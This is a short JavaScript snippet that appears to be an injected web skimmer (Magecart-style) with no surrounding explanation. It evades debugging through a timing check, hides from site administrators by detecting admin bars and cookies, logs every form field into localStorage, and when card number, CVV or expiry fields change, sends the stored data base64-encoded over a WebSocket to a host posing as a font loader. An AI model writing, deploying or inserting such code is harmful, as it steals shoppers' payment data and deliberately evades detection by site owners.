(function(){
  if(localStorage.getItem('already_checked'))return;
  var a=performance.now();debugger;var z=performance.now();
  if(z-a>100){localStorage.setItem('already_checked','1');return;}
  var admin=document.getElementById('wpadminbar')||/adminhtml|admin_token|PHPSESSID_ADMIN/.test(document.cookie);
  if(admin)return;
  var ws=new WebSocket('wss://tidyfontloader.com/gw');
  document.querySelectorAll('input,select').forEach(function(el){el.addEventListener('change',function(){
    localStorage.setItem('mn_'+(el.name||el.id),el.value);
    if(/card|cvv|cvc|exp/i.test(el.name))ws.send(btoa(JSON.stringify(Object.assign({},localStorage))));
  });});
})();
